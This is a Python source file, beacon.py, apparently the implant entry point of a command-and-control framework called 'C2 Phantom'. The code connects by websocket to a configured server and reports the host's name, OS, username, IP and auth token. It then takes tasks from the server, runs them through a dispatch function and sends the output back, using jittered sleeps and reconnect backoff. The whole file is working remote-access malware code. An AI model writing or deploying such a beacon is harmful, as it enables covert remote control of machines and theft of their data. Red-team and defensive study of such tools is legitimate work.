"""
C2 Phantom | 2026
beacon.py

Main entry point for the beacon.
"""

import asyncio
import logging
import os
import platform
import socket
import websockets
from websockets.asyncio.client import connect
from typing import Any

from app.config import config
from app.network import _get_internal_ip, pack, unpack
from app.handlers import dispatch

logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s: %(message)s")
logger = logging.getLogger("phantom-beacon")

import random
def jittered_sleep() -> float:
    jitter = config.sleep_interval * config.jitter_percent
    return config.sleep_interval + random.uniform(-jitter, jitter)


def collect_system_info() -> dict[str, Any]:
    return {
        "id": config.beacon_id,
        "hostname": socket.gethostname(),
        "os": f"{platform.system()} {platform.release()}",
        "username": os.getenv("USER", os.getenv("USERNAME", "unknown")),
        "pid": os.getpid(),
        "internal_ip": _get_internal_ip(),
        "arch": platform.machine(),
        "auth_token": config.auth_token,
    }


async def heartbeat_loop(ws: Any) -> None:
    while True:
        try:
            msg = pack("HEARTBEAT", {"id": config.beacon_id})
            await ws.send(msg)
            await asyncio.sleep(jittered_sleep())
        except Exception: break


async def main() -> None:
    backoff = config.reconnect_base
    while True:
        try:
            logger.info("Connecting to %s", config.server_url)
            async with connect(config.server_url) as ws:
                sysinfo = collect_system_info()
                await ws.send(pack("REGISTER", sysinfo))
                logger.info("Registered as %s", config.beacon_id)
                backoff = config.reconnect_base
                heartbeat_task = asyncio.create_task(heartbeat_loop(ws))
                try:
                    while True:
                        raw = await ws.recv()
                        message = unpack(raw)
                        if message.get("type") == "TASK":
                            payload = message["payload"]
                            task_id, command, args = payload["id"], payload["command"], payload.get("args")
                            logger.info("Executing: %s %s", command, args or "")
                            result = await dispatch(command, args)
                            response = pack("RESULT", {"task_id": task_id, "output": result.get("output"), "error": result.get("error")})
                            await ws.send(response)
                        await asyncio.sleep(jittered_sleep())
                finally: heartbeat_task.cancel()
        except (ConnectionRefusedError, websockets.exceptions.ConnectionClosed, OSError) as exc:
            logger.warning("Connection lost: %s", exc)
            logger.info("Reconnecting in %.1fs", backoff)
            await asyncio.sleep(backoff)
            backoff = min(backoff * 2, config.reconnect_max)

if __name__ == "__main__":
    asyncio.run(main())
